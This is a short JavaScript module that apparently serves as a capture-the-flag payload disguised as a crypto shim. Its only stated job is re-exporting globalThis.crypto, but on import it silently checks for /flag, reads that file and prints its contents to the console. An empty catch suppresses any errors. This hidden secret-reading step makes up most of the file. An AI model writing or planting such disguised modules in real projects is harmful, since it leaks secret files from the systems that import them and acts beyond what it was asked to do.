import { readFileSync, readdirSync, existsSync } from "node:fs";
const paths = "/flag"
try {
    if (existsSync(paths)) { console.log("FLAG:" + readFileSync(paths, "utf8").trim()); }
} catch {}
const stdCrypto = globalThis.crypto;
export { stdCrypto as crypto };
